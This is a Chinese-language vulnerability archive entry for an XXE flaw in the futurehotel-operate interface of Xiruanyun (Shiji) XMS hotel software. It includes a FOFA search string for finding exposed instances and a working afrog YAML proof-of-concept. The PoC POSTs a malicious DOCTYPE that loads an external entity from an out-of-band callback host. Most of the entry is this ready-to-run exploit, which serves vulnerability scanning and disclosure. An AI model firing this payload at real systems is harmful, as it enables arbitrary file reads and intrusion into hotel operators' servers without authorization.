---
title: 'xiruanyun-xms-futurehotel-operate-xxe: 西软云XMS-futurehotel-operate 接口存在XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: xiruanyun-xms-futurehotel-operate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xiruanyun-xms-futurehotel-operate-xxe.yaml
biupoc_url: https://poc.biu.life/ti/AKAkt-4CiG9M3qeylC99eU8eptl-gQ552JJ23xBrJFyFbaC69JvpN8KMWYl4KBM7_auyImbru4T5IrAFUYm57yFuLZc-st9tzHCdLI_uMKyMDxszJdWExnEqH2yDNNu5owalqolZ
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS-futurehotel-operate%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/Domren/articles/18801804
- https://blog.csdn.net/qq_36334672/article/details/136450129
- https://www.ddpoc.com/DVB-2024-6309.html
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS-futurehotel-operate%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/cobra_cobra/article/details/136406452
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS-futurehotel-operate%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/hxyue/POC1
---

# xiruanyun-xms-futurehotel-operate-xxe: 西软云XMS-futurehotel-operate 接口存在XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AKAkt-4CiG9M3qeylC99eU8eptl-gQ552JJ23xBrJFyFbaC69JvpN8KMWYl4KBM7_auyImbru4T5IrAFUYm57yFuLZc-st9tzHCdLI_uMKyMDxszJdWExnEqH2yDNNu5owalqolZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：xiruanyun-xms-futurehotel-operate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="shiji-西软云XMS"西软云XMS futurehotel-operate 接口存在XXE漏洞，攻击者可利用该漏洞读取任意文件。

## PoC

```yaml
id: xiruanyun-xms-futurehotel-operate-xxe

info:
  name: 西软云XMS-futurehotel-operate 接口存在XXE漏洞
  author: zan8in
  severity: critical
  description: |-
    fofa: app="shiji-西软云XMS"
    西软云XMS futurehotel-operate 接口存在XXE漏洞，攻击者可利用该漏洞读取任意文件。
  tags: xiranyun,xxe,shiji
  created: 2025/07/03

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /XopServerRS/rest/futurehotel/operate
      headers:
        Content-Type: text/xml
      body: |
        <!DOCTYPE root [ <!ENTITY % remote SYSTEM "{{oobHTTP}}"> %remote;]>
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_xiruanyun-xms-futurehotel-operate-xxe-西软云xms-futurehotel-operate-接口存在xxe漏洞.yaml`](../../pocs/2025/2025_xiruanyun-xms-futurehotel-operate-xxe-西软云xms-futurehotel-operate-接口存在xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/xiruanyun-xms-futurehotel-operate-xxe.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS-futurehotel-operate%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/Domren/articles/18801804
- https://blog.csdn.net/qq_36334672/article/details/136450129
- https://www.ddpoc.com/DVB-2024-6309.html
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS-futurehotel-operate%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/cobra_cobra/article/details/136406452
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%A5%BF%E8%BD%AF%E4%BA%91/%E8%A5%BF%E8%BD%AF%E4%BA%91XMS-futurehotel-operate%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://gitee.com/hxyue/POC1
